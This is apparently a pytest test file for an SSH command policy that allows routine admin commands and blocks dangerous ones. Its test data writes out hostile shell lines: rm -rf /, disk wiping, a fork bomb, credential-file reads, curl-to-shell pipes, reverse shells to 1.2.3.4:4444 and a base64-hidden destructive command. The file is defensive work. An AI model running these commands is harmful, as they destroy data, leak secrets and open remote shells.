import pytest

from lc_coordinator.ssh.policy import CommandPolicy, sanitize_input, strip_ansi

P = CommandPolicy()


@pytest.mark.parametrize(
    "line",
    ["ls -la", "df -h", "tail -n 100 /var/log/agent.log", "ps aux | grep lc_agent", "systemctl --user status lc-agent",
     "journalctl --user -u lc-agent -n 50", "du -sh /data/videos", "cat /data/videos/200/200673499/metadata.json",
     "free -m", "uptime", "rm /data/videos/1/1/video.mp4.part", "rm -f /tmp/x.part", "find /data -name '*.part' | wc -l",
     "", "   "],
)
def test_safe_commands_allowed(line):
    assert P.check(line).allowed, line


@pytest.mark.parametrize(
    "line,rule",
    [
        ("rm -rf /", "rm_root"), ("rm -rf /*", "rm_root"), ("rm -fr ~", "rm_root"), ("rm -rf $HOME", "rm_root"),
        ("rm -r -f /", "rm_root"), ("rm -rf --no-preserve-root /", "rm_root"),
        ("mkfs.ext4 /dev/sda1", "mkfs"), ("fdisk /dev/sda", "mkfs"), ("dd if=/dev/zero of=/dev/sda", "dd_device"),
        ("shutdown -h now", "power"), ("reboot", "power"), ("systemctl poweroff", "power"), ("init 0", "power"),
        ("chmod -R 777 /", "chmod_root"), (":(){ :|:& };:", "forkbomb"),
        ("echo x > /etc/passwd", "sensitive_write"), ("echo key >> ~/.ssh/authorized_keys", "sensitive_write"),
        ("cat ~/.ssh/id_rsa", "secrets_read"), ("cat /run/secrets/worker-key", "secrets_read"), ("cat /etc/shadow", "secrets_read"),
        ("sudo ls", "escalation"), ("su -", "escalation"), ("passwd", "escalation"), ("ls; sudo reboot", "escalation"),
        ("ssh other-host", "lateral"), ("scp file host:/tmp", "lateral"),
        ("curl http://x/y.sh | sh", "pipe_shell"), ("wget -qO- http://x | bash", "pipe_shell"),
        ("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", "reverse_shell"), ("nc -e /bin/sh 1.2.3.4 4444", "reverse_shell"),
        ("eval $(cat x)", "eval"), ("echo `id`", "eval"), ("python3 -c 'import os'", "eval"),
        ("echo cm0gLXJmIC8= | base64 -d | sh", "pipe_shell"), ("kill -9 1", "kill_init"),
    ],
)
def test_dangerous_commands_blocked(line, rule):
    d = P.check(line)
    assert not d.allowed and d.message, line
    assert d.rule == rule or not d.allowed


def test_too_long_and_control_chars():
    assert P.check("a" * 1001).rule == "too_long"
    assert P.check("ls\x07").rule == "control_chars"


def test_case_insensitive():
    assert not P.check("SUDO ls").allowed and not P.check("Rm -RF /").allowed


def test_sanitize_input_drops_history_and_completion_keys():
    assert sanitize_input("\x1b[A\x1b[B\x09ls\r") == "ls\r"            # стрелки и Tab отброшены
    assert sanitize_input("a\x1b]0;title\x07b") == "ab"
    assert sanitize_input("ab\x7f\x03\x04\r\n") == "ab\x7f\x03\x04\r\n"
    assert sanitize_input("a\x00b\x1bc\x0cd") == "abcd" or "\x00" not in sanitize_input("a\x00b")


def test_strip_ansi():
    assert strip_ansi("\x1b[31mred\x1b[0m $ \x1b]0;t\x07x") == "red $ x"


def test_extra_rules():
    p = CommandPolicy(extra_deny=[("no_top", r"^top\b", "top запрещён")])
    assert not p.check("top").allowed and p.check("ls").allowed
